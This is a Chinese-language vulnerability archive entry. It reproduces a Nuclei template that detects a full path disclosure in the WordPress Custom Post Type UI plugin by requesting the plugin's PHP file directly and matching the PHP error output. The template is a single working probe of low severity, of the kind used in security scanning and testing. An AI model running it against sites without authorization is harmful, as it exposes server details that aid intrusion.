---
title: 'wp-custom-post-type-ui-fpd: WordPress Custom Post Type UI - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Custom Post Type UI
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-custom-post-type-ui-fpd.yaml
biupoc_url: https://poc.biu.life/ti/x1a724DPtAPTwjvpziOa_R1CKE8na-poi1I-uLB6zsfxSRx9b-q6rQ-J86mRxzW0xWm3wtrc1O8Dpz1MABRH6xDgcdgx60kfyac9JHK3koyvsxvyxdfUv-KfOwXqDSbhLOSm
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-custom-post-type-ui-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-custom-post-type-ui-full-path-disclosure_28454
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20562810204
- https://cve.imfht.com/poc_detail/978e4af94c2f09fc7f5c1c97ffc8c576143ac97c
---

# wp-custom-post-type-ui-fpd: WordPress Custom Post Type UI - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x1a724DPtAPTwjvpziOa_R1CKE8na-poi1I-uLB6zsfxSRx9b-q6rQ-J86mRxzW0xWm3wtrc1O8Dpz1MABRH6xDgcdgx60kfyac9JHK3koyvsxvyxdfUv-KfOwXqDSbhLOSm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Custom Post Type UI
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected WordPress Custom Post Type UI exposes internal file system path through direct file access.

## PoC

```yaml
id: wp-custom-post-type-ui-fpd

info:
  name: WordPress Custom Post Type UI - Full Path Disclosure
  author: 0x_Akoko
  severity: low
  description: |
    Detected WordPress Custom Post Type UI exposes internal file system path through direct file access.
  reference:
    - https://wordpress.org/plugins/custom-post-type-ui/
    - https://github.com/WebDevStudios/custom-post-type-ui
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
    verified: true
  tags: wordpress,fpd,wp-plugin,custom-post-type-ui,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/custom-post-type-ui/custom-post-type-ui.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/custom-post-type-ui/")'
          - 'contains_all(body, "Fatal error", "Call to undefined function") || contains_all(body, "Warning:", "failed to open stream")'
        condition: and
# digest: 4b0a00483046022100c51793f39ff956466d6fdda3847cadbe389bbeafd44b5be3940105356e42001a022100fa7efa12d6211fbd8693394ec2ad8123e7d50e5f189d99c4dc17da95d83b88b9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-custom-post-type-ui-fpd-wordpress-custom-post-type-ui-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-custom-post-type-ui-fpd-wordpress-custom-post-type-ui-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-custom-post-type-ui-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-custom-post-type-ui-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-custom-post-type-ui-full-path-disclosure_28454
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20562810204
- https://cve.imfht.com/poc_detail/978e4af94c2f09fc7f5c1c97ffc8c576143ac97c
